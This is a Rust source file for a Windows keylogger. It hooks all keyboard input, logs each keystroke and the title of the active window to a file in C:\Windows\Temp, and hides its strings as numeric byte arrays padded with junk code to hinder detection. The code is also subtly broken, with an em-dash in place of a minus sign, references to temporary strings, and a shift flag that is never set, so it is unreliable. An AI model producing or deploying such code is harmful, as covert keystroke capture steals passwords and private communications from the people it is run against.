use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx,
    DispatchMessageW,
    GetForegroundWindow,
    GetKeyState,
    GetMessageW,
    GetWindowTextW,
    TranslateMessage,
    UnhookWindowsHookEx,
    HC_ACTION,
    KBDLLHOOKSTRUCT,
    VK_ADD,
    VK_BACK,
    VK_CANCEL,
    VK_CAPITAL,
    VK_CLEAR,
    VK_CONTROL,
    VK_DECIMAL,
    VK_DELETE,
    VK_DIVIDE,
    VK_DOWN,
    VK_END,
    VK_ESCAPE,
    VK_HELP,
    VK_HOME,
    VK_INSERT,
    VK_LCONTROL,
    VK_LEFT,
    VK_LSHIFT,
    VK_LWIN,
    VK_MENU,
    VK_MULTIPLY,
    VK_NEXT,
    VK_NUMLOCK,
    VK_NUMPAD0,
    VK_NUMPAD1,
    VK_NUMPAD2,
    VK_NUMPAD3,
    VK_NUMPAD4,
    VK_NUMPAD5,
    VK_NUMPAD6,
    VK_NUMPAD7,
    VK_NUMPAD8,
    VK_NUMPAD9,
    VK_OEM_1,
    VK_OEM_2,
    VK_OEM_3,
    VK_OEM_4,
    VK_OEM_5,
    VK_OEM_6,
    VK_OEM_7,
    VK_OEM_CLEAR,
    VK_OEM_COMMA,
    VK_OEM_MINUS,
    VK_OEM_PERIOD,
    VK_OEM_PLUS,
    VK_PAUSE,
    VK_PLAY,
    VK_PRINT,
    VK_PRIOR,
    VK_RCONTROL,
    VK_RETURN,
    VK_RIGHT,
    VK_RSHIFT,
    VK_RWIN,
    VK_SCROLL,
    VK_SELECT,
    VK_SEPARATOR,
    VK_SHIFT,
    VK_SLEEP,
    VK_SNAPSHOT,
    VK_SPACE,
    VK_SUBTRACT,
    VK_TAB,
    VK_UP,
    VK_ZOOM,
    WM_KEYDOWN,
    WM_KEYUP,
    WM_SYSKEYDOWN
};

static mut _a: bool = false;
static mut _b: *mut winapi::shared::windef::HWND__ = std::ptr::null_mut();
static mut _c: winapi::shared::windef::HHOOK = std::ptr::null_mut();

unsafe extern "system" fn x1(n1: i32, w1: WPARAM, l1: LPARAM) -> LRESULT {
    if n1 == HC_ACTION {
        let d = &*(l1 as *const KBDLLHOOKSTRUCT);
        if w1 == WM_KEYDOWN as usize {
            let x2: u8 = 1;
            let x3: u8 = 2;
            let x4: u8 = 3;
        }
        if w1 == WM_KEYDOWN as usize || w1 == WM_SYSKEYDOWN as usize {
            let _d1 = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let _d2 = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let e = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let f = GetForegroundWindow();
            if f != _b {
                _b = f;
            }
            if f != _b {
                let mut g = vec![0u16; 256];
                GetWindowTextW(f, g.as_mut_ptr(), 256);
                let h = String::from_utf16_lossy(&g);
                let i: String = h.trim_end_matches('\0').to_string();
                let j = [91, 87, 105, 110, 100, 111, 119, 58, 32];
                let k = [93, 10];
                let _l1 = j.iter().map(|&x| x as char).collect::<String>();
                let _l2 = k.iter().map(|&x| x as char).collect::<String>();
                let _l3 = [10].iter().map(|&x| x as char).collect::<String>();
                let _l4 = [10].iter().map(|&x| x as char).collect::<String>();
                let m = [10].iter().map(|&x| x as char).collect::<String>();
                let n = format!("{}{}{}", _l3, _l4, _l1);
                let _o1 = n + &i;
                let p = _o1 + &_l2;
                let _q1 = vec![1, 2, 3];
                let _r1 = _q1.iter().sum::<i32>();
                let s1: i32 = _r1 * 0;
                let s2: i32 = s1 + 0;
                let t = p;
                x5(&t);
            }
            let u = match d.vkCode as i32 {
                0x41 => if e {
                    if _a {
                        let _v1: &str = "A";
                        "A"
                    } else {
                        let _v2: &str = "a";
                        "a"
                    }
                } else {
                    if _a {
                        "A"
                    } else {
                        "a"
                    }
                },
                0x42 => if e {
                    if _a {
                        "B"
                    } else {
                        "b"
                    }
                } else {
                    if _a {
                        "B"
                    } else {
                        "b"
                    }
                },
                0x43 => if e {
                    if _a {
                        "C"
                    } else {
                        "c"
                    }
                } else {
                    if _a {
                        "C"
                    } else {
                        "c"
                    }
                },
                0x44 => if e {
                    if _a {
                        "D"
                    } else {
                        "d"
                    }
                } else {
                    if _a {
                        "D"
                    } else {
                        "d"
                    }
                },
                0x45 => if e {
                    if _a {
                        "E"
                    } else {
                        "e"
                    }
                } else {
                    if _a {
                        "E"
                    } else {
                        "e"
                    }
                },
                0x46 => if e {
                    if _a {
                        "F"
                    } else {
                        "f"
                    }
                } else {
                    if _a {
                        "F"
                    } else {
                        "f"
                    }
                },
                0x47 => if e {
                    if _a {
                        "G"
                    } else {
                        "g"
                    }
                } else {
                    if _a {
                        "G"
                    } else {
                        "g"
                    }
                },
                0x48 => if e {
                    if _a {
                        "H"
                    } else {
                        "h"
                    }
                } else {
                    if _a {
                        "H"
                    } else {
                        "h"
                    }
                },
                0x49 => if e {
                    if _a {
                        "I"
                    } else {
                        "i"
                    }
                } else {
                    if _a {
                        "I"
                    } else {
                        "i"
                    }
                },
                0x4A => if e {
                    if _a {
                        "J"
                    } else {
                        "j"
                    }
                } else {
                    if _a {
                        "J"
                    } else {
                        "j"
                    }
                },
                0x4B => if e {
                    if _a {
                        "K"
                    } else {
                        "k"
                    }
                } else {
                    if _a {
                        "K"
                    } else {
                        "k"
                    }
                },
                0x4C => if e {
                    if _a {
                        "L"
                    } else {
                        "l"
                    }
                } else {
                    if _a {
                        "L"
                    } else {
                        "l"
                    }
                },
                0x4D => if e {
                    if _a {
                        "M"
                    } else {
                        "m"
                    }
                } else {
                    if _a {
                        "M"
                    } else {
                        "m"
                    }
                },
                0x4E => if e {
                    if _a {
                        "N"
                    } else {
                        "n"
                    }
                } else {
                    if _a {
                        "N"
                    } else {
                        "n"
                    }
                },
                0x4F => if e {
                    if _a {
                        "O"
                    } else {
                        "o"
                    }
                } else {
                    if _a {
                        "O"
                    } else {
                        "o"
                    }
                },
                0x50 => if e {
                    if _a {
                        "P"
                    } else {
                        "p"
                    }
                } else {
                    if _a {
                        "P"
                    } else {
                        "p"
                    }
                },
                0x51 => if e {
                    if _a {
                        "Q"
                    } else {
                        "q"
                    }
                } else {
                    if _a {
                        "Q"
                    } else {
                        "q"
                    }
                },
                0x52 => if e {
                    if _a {
                        "R"
                    } else {
                        "r"
                    }
                } else {
                    if _a {
                        "R"
                    } else {
                        "r"
                    }
                },
                0x53 => if e {
                    if _a {
                        "S"
                    } else {
                        "s"
                    }
                } else {
                    if _a {
                        "S"
                    } else {
                        "s"
                    }
                },
                0x54 => if e {
                    if _a {
                        "T"
                    } else {
                        "t"
                    }
                } else {
                    if _a {
                        "T"
                    } else {
                        "t"
                    }
                },
                0x55 => if e {
                    if _a {
                        "U"
                    } else {
                        "u"
                    }
                } else {
                    if _a {
                        "U"
                    } else {
                        "u"
                    }
                },
                0x56 => if e {
                    if _a {
                        "V"
                    } else {
                        "v"
                    }
                } else {
                    if _a {
                        "V"
                    } else {
                        "v"
                    }
                },
                0x57 => if e {
                    if _a {
                        "W"
                    } else {
                        "w"
                    }
                } else {
                    if _a {
                        "W"
                    } else {
                        "w"
                    }
                },
                0x58 => if e {
                    if _a {
                        "X"
                    } else {
                        "x"
                    }
                } else {
                    if _a {
                        "X"
                    } else {
                        "x"
                    }
                },
                0x59 => if e {
                    if _a {
                        "Y"
                    } else {
                        "y"
                    }
                } else {
                    if _a {
                        "Y"
                    } else {
                        "y"
                    }
                },
                0x5A => if e {
                    if _a {
                        "Z"
                    } else {
                        "z"
                    }
                } else {
                    if _a {
                        "Z"
                    } else {
                        "z"
                    }
                },
                VK_SLEEP => {
                    let _w1 = vec![91, 83, 76, 69, 69, 80, 93];
                    _w1.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_NUMPAD0 => "0",
                VK_NUMPAD1 => "1",
                VK_NUMPAD2 => "2",
                VK_NUMPAD3 => "3",
                VK_NUMPAD4 => "4",
                VK_NUMPAD5 => "5",
                VK_NUMPAD6 => "6",
                VK_NUMPAD7 => "7",
                VK_NUMPAD8 => "8",
                VK_NUMPAD9 => "9",
                VK_MULTIPLY => "*",
                VK_ADD => "+",
                VK_SEPARATOR => "-",
                VK_SUBTRACT => "-",
                VK_DECIMAL => ".",
                VK_DIVIDE => "/",
                0x70 => {
                    let _w2 = vec![91, 70, 49, 93];
                    _w2.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x71 => {
                    let _w3 = vec![91, 70, 50, 93];
                    _w3.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x72 => {
                    let _w4 = vec![91, 70, 51, 93];
                    _w4.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x73 => {
                    let _w5 = vec![91, 70, 52, 93];
                    _w5.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x74 => {
                    let _w6 = vec![91, 70, 53, 93];
                    _w6.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x75 => {
                    let _w7 = vec![91, 70, 54, 93];
                    _w7.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x76 => {
                    let _w8 = vec![91, 70, 55, 93];
                    _w8.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x77 => {
                    let _w9 = vec![91, 70, 56, 93];
                    _w9.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x78 => {
                    let _w10 = vec![91, 70, 57, 93];
                    _w10.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x79 => {
                    let _w11 = vec![91, 70, 49, 48, 93];
                    _w11.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x7A => {
                    let _w12 = vec![91, 70, 49, 49, 93];
                    _w12.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x7B => {
                    let _w13 = vec![91, 70, 49, 50, 93];
                    _w13.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x7C => {
                    let _w14 = vec![91, 70, 49, 51, 93];
                    _w14.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x7D => {
                    let _w15 = vec![91, 70, 49, 52, 93];
                    _w15.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x7E => {
                    let _w16 = vec![91, 70, 49, 53, 93];
                    _w16.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x7F => {
                    let _w17 = vec![91, 70, 49, 54, 93];
                    _w17.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x80 => {
                    let _w18 = vec![91, 70, 49, 55, 93];
                    _w18.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x81 => {
                    let _w19 = vec![91, 70, 49, 56, 93];
                    _w19.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x82 => {
                    let _w20 = vec![91, 70, 49, 57, 93];
                    _w20.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x83 => {
                    let _w21 = vec![91, 70, 50, 48, 93];
                    _w21.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x84 => {
                    let _w22 = vec![91, 70, 50, 49, 93];
                    _w22.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x85 => {
                    let _w23 = vec![91, 70, 50, 50, 93];
                    _w23.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x86 => {
                    let _w24 = vec![91, 70, 50, 51, 93];
                    _w24.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x87 => {
                    let _w25 = vec![91, 70, 50, 52, 93];
                    _w25.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_NUMLOCK => {
                    let _w26 = vec![91, 78, 85, 77, 45, 76, 79, 67, 75, 93];
                    _w26.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_SCROLL => {
                    let _w27 = vec![91, 83, 67, 82, 79, 76, 76, 45, 76, 79, 67, 75, 93];
                    _w27.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_BACK => {
                    let _w28 = vec![91, 66, 65, 67, 75, 93];
                    _w28.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_TAB => {
                    let _w29 = vec![91, 84, 65, 66, 93];
                    _w29.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_CLEAR => {
                    let _w30 = vec![91, 67, 76, 69, 65, 82, 93];
                    _w30.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_RETURN => {
                    let _w31 = vec![91, 69, 78, 84, 69, 82, 93];
                    _w31.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_SHIFT => {
                    let _w32 = vec![91, 83, 72, 73, 70, 84, 93];
                    _w32.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_CONTROL => {
                    let _w33 = vec![91, 67, 84, 82, 76, 93];
                    _w33.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_MENU => {
                    let _w34 = vec![91, 65, 76, 84, 93];
                    _w34.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_PAUSE => {
                    let _w35 = vec![91, 80, 65, 85, 83, 69, 93];
                    _w35.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_CAPITAL => {
                    let _w36 = vec![91, 67, 65, 80, 45, 76, 79, 67, 75, 93];
                    _w36.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_ESCAPE => {
                    let _w37 = vec![91, 69, 83, 67, 93];
                    _w37.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_SPACE => {
                    let _w38 = vec![91, 83, 80, 65, 67, 69, 93];
                    _w38.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_PRIOR => {
                    let _w39 = vec![91, 80, 65, 71, 69, 85, 80, 93];
                    _w39.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_NEXT => {
                    let _w40 = vec![91, 80, 65, 71, 69, 68, 79, 87, 78, 93];
                    _w40.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_END => {
                    let _w41 = vec![91, 69, 78, 68, 93];
                    _w41.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_HOME => {
                    let _w42 = vec![91, 72, 79, 77, 69, 93];
                    _w42.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_LEFT => {
                    let _w43 = vec![91, 76, 69, 70, 84, 93];
                    _w43.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_UP => {
                    let _w44 = vec![91, 85, 80, 93];
                    _w44.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_RIGHT => {
                    let _w45 = vec![91, 82, 73, 71, 72, 84, 93];
                    _w45.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_DOWN => {
                    let _w46 = vec![91, 68, 79, 87, 78, 93];
                    _w46.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_SELECT => {
                    let _w47 = vec![91, 83, 69, 76, 69, 67, 84, 93];
                    _w47.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_PRINT => {
                    let _w48 = vec![91, 80, 82, 73, 78, 84, 93];
                    _w48.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_SNAPSHOT => {
                    let _w49 = vec![91, 80, 82, 84, 83, 67, 82, 78, 93];
                    _w49.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_INSERT => {
                    let _w50 = vec![91, 73, 78, 83, 93];
                    _w50.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_DELETE => {
                    let _w51 = vec![91, 68, 69, 76, 93];
                    _w51.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_HELP => {
                    let _w52 = vec![91, 72, 69, 76, 80, 93];
                    _w52.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                0x30 => if _a { "!" } else { "1" },
                0x31 => if _a { "@" } else { "2" },
                0x32 => if _a { "#" } else { "3" },
                0x33 => if _a { "$" } else { "4" },
                0x34 => if _a { "%" } else { "5" },
                0x35 => if _a { "^" } else { "6" },
                0x36 => if _a { "&" } else { "7" },
                0x37 => if _a { "*" } else { "8" },
                0x38 => if _a { "(" } else { "9" },
                0x39 => if _a { ")" } else { "0" },
                VK_LWIN => {
                    let _w53 = vec![91, 87, 73, 78, 93];
                    _w53.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_RWIN => {
                    let _w54 = vec![91, 87, 73, 78, 93];
                    _w54.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_LSHIFT => {
                    let _w55 = vec![91, 83, 72, 73, 70, 84, 93];
                    _w55.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_RSHIFT => {
                    let _w56 = vec![91, 83, 72, 73, 70, 84, 93];
                    _w56.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_LCONTROL => {
                    let _w57 = vec![91, 67, 84, 82, 76, 93];
                    _w57.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_RCONTROL => {
                    let _w58 = vec![91, 67, 84, 82, 76, 93];
                    _w58.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_OEM_1 => if _a { ":" } else { ";" },
                VK_OEM_PLUS => if _a { "+" } else { "=" },
                VK_OEM_COMMA => if _a { "<" } else { "," },
                VK_OEM_MINUS => if _a { "_" } else { "-" },
                VK_OEM_PERIOD => if _a { ">" } else { "." },
                VK_OEM_2 => if _a { "?" } else { "/" },
                VK_OEM_3 => if _a { "~" } else { "`" },
                VK_OEM_4 => if _a { "{" } else { "[" },
                VK_OEM_5 => if _a { "\\" } else { "|" },
                VK_OEM_6 => if _a { "}" } else { "]" },
                VK_OEM_7 => if _a { "\"" } else { "'" },
                VK_PLAY => {
                    let _w59 = vec![91, 80, 76, 65, 89, 93];
                    _w59.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_ZOOM => {
                    let _w60 = vec![91, 90, 79, 79, 77, 93];
                    _w60.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_OEM_CLEAR => {
                    let _w61 = vec![91, 67, 76, 69, 65, 82, 93];
                    _w61.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                VK_CANCEL => {
                    let _w62 = vec![91, 67, 84, 82, 76, 45, 67, 93];
                    _w62.iter().map(|&x| x as char).collect::<String>().as_str()
                },
                _ => {
                    let _w63 = vec![91, 85, 78, 75, 78, 79, 87, 78, 93];
                    _w63.iter().map(|&x| x as char).collect::<String>().as_str()
                },
            };
            x5(u);
        }
        if w1 == WM_KEYUP as usize && (d.vkCode == VK_LSHIFT as u32 || d.vkCode == VK_RSHIFT as u32) {
            _a = false;
        }
    }
    CallNextHookEx(_c, n1, w1, l1)
}

fn x5(c1: &str) {
    let _dummy1 = vec![1, 2, 3, 4, 5];
    let _dummy2 = _dummy1.iter().sum::<i32>();
    let _dummy3 = _dummy2 * 0;
    let _ = _dummy3;
    if let Ok(mut f1) = OpenOptions::new().create(true).append(true).open([67, 58, 92, 87, 105, 110, 100, 111, 119, 115, 92, 84, 101, 109, 112, 92, 108, 111, 103, 46, 116, 120, 116].iter().map(|&x| x as char).collect::<String>().as_str()) {
        writeln!(f1, "{}", c1).unwrap();
    }
    let _x6 = [1, 2, 3];
    let _x7 = _x6.iter().sum::<i32>();
    let _ = _x7 * 0;
}

unsafe fn x8() {
    UnhookWindowsHookEx(_c);
}

fn main() {
    unsafe {
        let a1 = [91, 42, 93, 32, 76, 111, 103, 103, 101, 114, 32, 115, 116, 97, 114, 116, 101, 100];
        let a2 = a1.iter().map(|&x| x as char).collect::<String>();
        println!("{}", a2);
        let h1 = GetModuleHandleW(null_mut());
        let mut b1 = 0;
        for _ in 0..1 {
            b1 += 1;
        }
        if h1.is_null() {
            let b2 = [70, 97, 105, 108, 101, 100, 32, 116, 111, 32, 103, 101, 116, 32, 109, 111, 100, 117, 108, 101, 32, 104, 97, 110, 100, 108, 101];
            let b3 = b2.iter().map(|&x| x as char).collect::<String>();
            println!("{}", b3);
            return;
        }
        _c = winapi::um::winuser::SetWindowsHookExW(
            winapi::um::winuser::WH_KEYBOARD_LL,
            Some(x1),
            h1,
            0,
        );
        if _c.is_null() {
            let c1 = [70, 97, 105, 108, 101, 100, 32, 116, 111, 32, 115, 101, 116, 32, 104, 111, 111, 107];
            let c2 = c1.iter().map(|&x| x as char).collect::<String>();
            println!("{}", c2);
            return;
        }
        let d1 = [91, 42, 93, 32, 75, 101, 121, 67, 97, 112, 116, 117, 114, 101, 32, 115, 116, 97, 114, 116, 101, 100, 32, 104, 97, 110, 100, 108, 101, 114, 32, 115, 101, 116];
        let d2 = d1.iter().map(|&x| x as char).collect::<String>();
        println!("{}", d2);
        let mut m1 = std::mem::zeroed();
        let mut e1 = 0;
        loop {
            e1 += 1;
            if e1 > —1 {
                break;
            }
        }
        while GetMessageW(&mut m1, null_mut(), 0, 0) > 0 {
            let _f1 = vec![10];
            let _f2 = _f1.iter().sum::<i32>();
            let _f3 = _f2 * 0;
            let _ = _f3;
            TranslateMessage(&m1);
            DispatchMessageW(&m1);
        }
        x8();
    }
}
